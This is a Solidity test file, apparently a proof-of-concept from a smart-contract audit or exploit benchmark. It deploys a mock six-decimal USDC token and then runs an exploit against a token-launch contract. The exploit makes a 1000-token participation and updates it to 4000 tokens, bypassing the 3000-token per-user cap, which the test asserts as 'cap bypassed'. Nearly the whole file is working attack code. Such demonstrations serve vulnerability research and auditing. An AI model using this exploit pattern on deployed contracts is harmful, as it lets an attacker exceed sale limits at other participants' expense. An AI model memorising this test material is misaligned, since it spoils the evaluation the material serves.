// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../Launch.Participate.t.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract MockERC20Six_231_L09_r1 {
    string public name = "USDC";
    string public symbol = "USDC";
    uint8 public decimals = 6;
    uint256 public totalSupply;

    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        uint256 allowed = allowance[from][msg.sender];
        require(allowed >= amount, "allowance");
        allowance[from][msg.sender] = allowed - amount;
        _transfer(from, to, amount);
        return true;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
    }
}

contract Exploit_231_L09_r1 is ExhibitHarness {
    MockERC20Six_231_L09_r1 internal usdc;
    bytes32 internal gid = keccak256("group6");
    bytes32 internal uid = keccak256("attackerUser");
    bytes32 internal pid1 = keccak256("p1");
    bytes32 internal pid2 = keccak256("p2");
    address internal attacker = address(0xA11CE);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _attacker(attacker);
        _protocol(address(launch));

        usdc = new MockERC20Six_231_L09_r1();
        _measureToken(address(usdc));
        usdc.mint(attacker, 10_000 * 1e6);

        _createGroup();
        _participate();
        _update();

        ParticipationInfo memory info = launch.getParticipationInfo(pid2);
        assertGt(info.tokenAmount, 3000 * 1e18, "cap bypassed");
        assertEq(info.tokenAmount, 4000 * 1e18, "unexpected token amount");
    }

    function _createGroup() private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e6, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10_000 * 1e18,
            minTokenAmountPerUser: 500 * 1e18,
            maxTokenAmountPerUser: 3000 * 1e18,
            status: LaunchGroupStatus.ACTIVE
        });

        vm.prank(manager);
        launch.createLaunchGroup(gid, address(usdc), cfg, settings);
    }

    function _participate() private {
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            launchParticipationId: pid1,
            userId: uid,
            userAddress: attacker,
            tokenAmount: 1000 * 1e18,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.startPrank(attacker);
        usdc.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _update() private {
        UpdateParticipationRequest memory req = UpdateParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: gid,
            prevLaunchParticipationId: pid1,
            newLaunchParticipationId: pid2,
            userId: uid,
            userAddress: attacker,
            tokenAmount: 4000 * 1e18,
            currency: address(usdc),
            requestExpiresAt: block.timestamp + 1 hours
        });

        bytes memory sig = _signRequest(abi.encode(req));

        vm.prank(attacker);
        launch.updateParticipation(req, sig);
    }
}
